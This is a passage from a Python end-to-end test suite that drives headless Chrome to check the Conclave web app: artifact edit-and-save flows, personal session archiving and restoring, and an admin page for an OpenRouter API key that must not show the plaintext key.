                            "[...document.querySelectorAll('[data-testid=\"conclave-confirm\"] button')].find(b => b.textContent === 'Keep editing')?.click()"
                        )
                        time.sleep(0.15)
                        assert "Unsaved edits" in (
                            cdp.eval("document.querySelector('aside.artifact-drawer')?.innerText || ''")
                        ), "Blocker 3: Cancel lost XLSX edits!"
                        cdp.eval(
                            "(() => { const b = [...document.querySelectorAll('aside.artifact-drawer button')].find(x => x.textContent.includes('Save as v2')); b?.click(); })()"
                        )
                        saved_v2 = False
                        for _ in range(30):
                            t_now = cdp.eval(
                                "document.querySelector('aside.artifact-drawer')?.innerText || ''"
                            )
                            assert "Could not save new version" not in t_now, (
                                f"Blocker 1: XLSX save failed: {t_now}"
                            )
                            if "v2" in t_now and "Unsaved edits" not in t_now:
                                saved_v2 = True
                                break
                            time.sleep(0.25)
                        assert saved_v2, "Blocker 1: XLSX did not advance cleanly to v2!"
                        arts_now = ana.get(f"/api/spaces/{sp}/artifacts").json()
                        xl_v2 = next(
                            (
                                a
                                for a in arts_now
                                if a["name"] == "Smoke_Model.xlsx" and a.get("version") == 2
                            ),
                            None,
                        )
                        assert xl_v2 is not None, f"expected v2 of Smoke_Model.xlsx in artifacts: {arts_now}"
                        xl_v2_det = ana.get(f"/api/spaces/{sp}/artifacts/{xl_v2['artifact_id']}").json()
                        assert any("777" in c["text"] for c in xl_v2_det["chunks"]), (
                            f"Blocker 1: saved XLSX v2 lost edit 777! chunks={xl_v2_det['chunks']}"
                        )
                cdp.eval(
                    "document.querySelector('aside.artifact-drawer button[aria-label=\"Close artifact drawer\"]')?.click()"
                )
                time.sleep(0.15)
                if mode == "docx":
                    assert cdp.eval(
                        "Boolean(document.querySelector('[data-testid=\"conclave-confirm\"]'))"
                    ), "HIGH-2/M7: closing dirty DOCX did not ask!"
                    cdp.eval(
                        "[...document.querySelectorAll('[data-testid=\"conclave-confirm\"] button')].find(b => b.textContent === 'Discard')?.click()"
                    )
                    time.sleep(0.15)

            time.sleep(1.0)
            ng_errors = [e for e in cdp.console_errors + cdp.exceptions if "NG0910" in e]
            assert not ng_errors, f"Angular NG0910 console errors: {ng_errors}"
            worker_404s = [(st, u) for st, u in cdp.failed_urls if st == 404 and u.startswith(EDGE)]
            assert not worker_404s, f"M9 unexpected 404 asset/worker loads: {worker_404s}"
    finally:
        stop_traps.set()
        udp_sock.close()
        proc.terminate()
        try:
            proc.wait(timeout=5)
        except subprocess.TimeoutExpired:
            proc.kill()
        trap_srv.shutdown()
        shutil.rmtree(user_dir, ignore_errors=True)

    assert exfil_hits == [], f"H2 FAILURE: sandboxed iframe reached exfil listener with: {exfil_hits}"


def test_personal_sessions_working_idle_swr_and_openrouter_admin_ui():
    """Verify multi-session Personal workspace (Working/Idle), smooth SWR nav, and OpenRouter Admin UI in Chrome."""
    chrome = _find_chrome()
    if not chrome:
        pytest.skip("No headless Chrome / Chromium binary available")

    cdp_port = _free_port()
    user_dir = tempfile.mkdtemp(prefix="conclave-chrome-ps-")
    proc = subprocess.Popen(
        [
            chrome,
            "--headless=new",
            "--disable-gpu",
            "--no-sandbox",
            f"--remote-debugging-port={cdp_port}",
            f"--user-data-dir={user_dir}",
            "about:blank",
        ],
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
    )
    created_sid: str | None = None
    ana = httpx.Client(base_url=EDGE, headers={"X-Conclave-User": "ana"}, timeout=20)
    frank = httpx.Client(base_url=EDGE, headers={"X-Conclave-User": "frank"}, timeout=20)
    key_steps = frank.get("/api/admin/provider-secrets").json()["openrouter"]["source"] != "stored"
    try:
        ws_url = None
        for _ in range(50):
            try:
                tabs = httpx.get(f"http://127.0.0.1:{cdp_port}/json/list", timeout=1).json()
                page_tab = next(
                    (t for t in tabs if t.get("type") == "page" and t.get("webSocketDebuggerUrl")), None
                )
                if page_tab:
                    ws_url = page_tab["webSocketDebuggerUrl"]
                    break
            except (httpx.HTTPError, OSError, ValueError):
                time.sleep(0.1)
                continue
            time.sleep(0.1)
        assert ws_url, "Chrome CDP did not become ready"

        with _CDP(ws_url) as cdp:
            cdp.call(
                "Emulation.setDeviceMetricsOverride",
                {"width": 1440, "height": 900, "deviceScaleFactor": 1, "mobile": False},
            )
            cdp.call("Page.navigate", {"url": f"{EDGE}/"})
            time.sleep(0.8)
            cdp.eval("localStorage.setItem('conclave.user', 'ana'); location.reload();")

            ready = False
            for _ in range(40):
                if cdp.eval("Boolean(document.querySelector('button[aria-label=\"New personal session\"]'))"):
                    ready = True
                    break
                time.sleep(0.2)
            assert ready, "Personal '+' button did not render"

            before_ids = {s["space_id"] for s in ana.get("/api/spaces").json() if s["kind"] == "personal"}
            cdp.eval("document.querySelector('button[aria-label=\"New personal session\"]')?.click()")

            for _ in range(30):
                after = [
                    s
                    for s in ana.get("/api/spaces").json()
                    if s["kind"] == "personal" and s["space_id"] not in before_ids
                ]
                if after:
                    created_sid = after[0]["space_id"]
                    break
                time.sleep(0.2)
            assert created_sid and created_sid.startswith("ps_"), (
                f"Expected new ps_* personal session, got {created_sid}"
            )

            nav_text = ""
            for _ in range(25):
                nav_text = cdp.eval("document.querySelector('nav.nav')?.innerText || ''")
                if "Chats" in nav_text and "New session" in nav_text:
                    break
                time.sleep(0.15)
            assert "Chats" in nav_text and "New session" in nav_text, (
                f"Expected the new session under Chats: {nav_text}"
            )
            title = ""
            for _ in range(25):
                title = cdp.eval("document.querySelector('header.head h1')?.innerText || ''")
                if "New session" in title:
                    break
                time.sleep(0.15)
            assert "New session" in title, title

            cdp.eval(
                """(() => {
                  const ta = document.querySelector('#msg');
                  if (!ta) return;
                  const setter = Object.getOwnPropertyDescriptor(HTMLTextAreaElement.prototype, 'value')?.set;
                  if (setter) setter.call(ta, 'Summarize Northwind credit exposure');
                  else ta.value = 'Summarize Northwind credit exposure';
                  ta.dispatchEvent(new Event('input', { bubbles: true }));
                })()"""
            )
            cdp.eval("document.querySelector('.composer button[type=\"submit\"]')?.click()")
            answered = False
            for _ in range(60):
                agent_txt = cdp.eval("document.querySelector('article.ai-turn')?.innerText || ''")
                if "Northwind" in agent_txt:
                    answered = True
                    break
                time.sleep(0.3)
            assert answered, "Personal session prompt did not deliver an agent answer"

            refreshed = next(s for s in ana.get("/api/spaces").json() if s["space_id"] == created_sid)
            assert "Northwind" in refreshed["name"], (
                f"Expected auto-title containing Northwind, got {refreshed['name']!r}"
            )

            cdp.eval(
                "document.querySelector('.session-item.is-active button[aria-label=\"Archive session\"]')?.click()"
            )
            time.sleep(0.25)
            assert cdp.eval("Boolean(document.querySelector('[data-testid=\"conclave-confirm\"]'))"), (
                "H8: Archive did not ask!"
            )
            cdp.eval(
                "[...document.querySelectorAll('[data-testid=\"conclave-confirm\"] button')].find(b => b.textContent === 'Cancel')?.click()"
            )
            time.sleep(0.25)
            assert any(s["space_id"] == created_sid for s in ana.get("/api/spaces").json()), (
                "H8: Cancel still archived session!"
            )

            cdp.eval(
                "document.querySelector('.session-item.is-active button[aria-label=\"Archive session\"]')?.click()"
            )
            time.sleep(0.15)
            cdp.eval(
                "[...document.querySelectorAll('[data-testid=\"conclave-confirm\"] button')].find(b => b.textContent === 'Archive')?.click()"
            )
            archived_done = False
            for _ in range(25):
                if not any(s["space_id"] == created_sid for s in ana.get("/api/spaces").json()):
                    archived_done = True
                    break
                time.sleep(0.15)
            assert archived_done, "Confirmed archive did not hide session"

            cdp.eval(
                "([...document.querySelectorAll('nav.nav button')].find(b => b.textContent.includes('Archived sessions')))?.click()"
            )
            restored_btn = False
            for _ in range(25):
                if cdp.eval(
                    "Boolean([...document.querySelectorAll('nav.nav button')].find(b => b.textContent.trim() === 'Restore'))"
                ):
                    restored_btn = True
                    break
                time.sleep(0.15)
            assert restored_btn, "H8: Restore button did not appear under Archived sessions"
            cdp.eval(
                "([...document.querySelectorAll('nav.nav button')].find(b => b.textContent.trim() === 'Restore'))?.click()"
            )
            restored_ok = False
            for _ in range(25):
                if any(s["space_id"] == created_sid for s in ana.get("/api/spaces").json()):
                    restored_ok = True
                    break
                time.sleep(0.15)
            assert restored_ok, "H8: Restore did not unarchive session"

            cdp.eval(
                "([...document.querySelectorAll('nav.nav button')].find(b => b.textContent.trim().startsWith('Inbox')))?.click()"
            )
            time.sleep(0.35)
            assert "Loading inbox" not in (cdp.eval("document.body.innerText || ''"))
            cdp.eval(
                "([...document.querySelectorAll('nav.nav button')].find(b => b.textContent.includes('Automations')))?.click()"
            )
            time.sleep(0.35)
            cdp.eval(
                "([...document.querySelectorAll('.page-tab')].find(b => b.textContent.includes('Skills')))?.click()"
            )
            time.sleep(0.35)
            assert "Loading skills" not in (cdp.eval("document.body.innerText || ''"))

            cdp.eval("localStorage.setItem('conclave.user', 'frank'); location.reload();")
            admin_ready = False
            for _ in range(40):
                if cdp.eval(
                    "Boolean(document.querySelector('.me')?.textContent.includes('Frank') && [...document.querySelectorAll('nav.nav button')].find(b => b.textContent.includes('Admin config')))"
                ):
                    admin_ready = True
                    break
                time.sleep(0.2)
            assert admin_ready, "Admin config button did not appear for frank"
            cdp.eval(
                "([...document.querySelectorAll('nav.nav button')].find(b => b.textContent.includes('Admin config')))?.click()"
            )
            plat_ready = False
            for _ in range(30):
                if cdp.eval(
                    "Boolean([...document.querySelectorAll('button')].find(b => b.textContent.includes('Platform')))"
                ):
                    plat_ready = True
                    break
                time.sleep(0.2)
            assert plat_ready, "Platform tab did not render"
            cdp.eval(
                "([...document.querySelectorAll('button')].find(b => b.textContent.includes('Platform')))?.click()"
            )
            time.sleep(0.4)

            if key_steps:
                secret_val = "sk-or-v1-e2e-chrome-test-998877"
                cdp.eval(
                    f"""(() => {{
                      const inp = document.querySelector('input[aria-label="OpenRouter API key"]');
                      if (!inp) return false;
                      const setter = Object.getOwnPropertyDescriptor(HTMLInputElement.prototype, 'value')?.set;
                      if (setter) setter.call(inp, {json.dumps(secret_val)});
                      else inp.value = {json.dumps(secret_val)};
                      inp.dispatchEvent(new Event('input', {{ bubbles: true }}));
                      return true;
                    }})()"""
                )
                cdp.eval(
                    "([...document.querySelectorAll('button')].find(b => b.textContent.trim() === 'Save key'))?.click()"
                )
                saved_ok = False
                for _ in range(25):
                    txt = cdp.eval("document.body.innerText || ''")
                    assert secret_val not in txt, (
                        "SECURITY VIOLATION: plaintext OpenRouter API key rendered in DOM!"
                    )
                    if "9877" in txt or "8877" in txt:
                        saved_ok = True
                        break
                    time.sleep(0.2)
                assert saved_ok, "OpenRouter secret hint did not appear after Save key"

                cdp.eval(
                    "([...document.querySelectorAll('button')].find(b => b.textContent.includes('Clear stored key')))?.click()"
                )
                time.sleep(0.4)
                sec_after = frank.get("/api/admin/provider-secrets").json()["openrouter"]
                assert sec_after["source"] != "stored", f"Expected stored key cleared, got {sec_after}"

            assert not cdp.console_errors and not cdp.exceptions, (
                f"Console/JS errors: {cdp.console_errors} {cdp.exceptions}"
            )
            err_404s = [
                (st, u)
                for st, u in cdp.failed_urls
                if st == 404 and u.startswith(EDGE) and "/api/send-checks/" not in u
            ]
            assert not err_404s, f"Unexpected 404s during nav: {err_404s}"
    finally:
        if created_sid:
            try:
                ana.patch(f"/api/spaces/{created_sid}", json={"archived": True})
            except httpx.HTTPError:
                assert True
        try:
            if key_steps:
                frank.delete("/api/admin/provider-secrets/openrouter")
        except httpx.HTTPError:
            assert True
        proc.terminate()
        try:
            proc.wait(timeout=5)
        except subprocess.TimeoutExpired:
            proc.kill()
        shutil.rmtree(user_dir, ignore_errors=True)
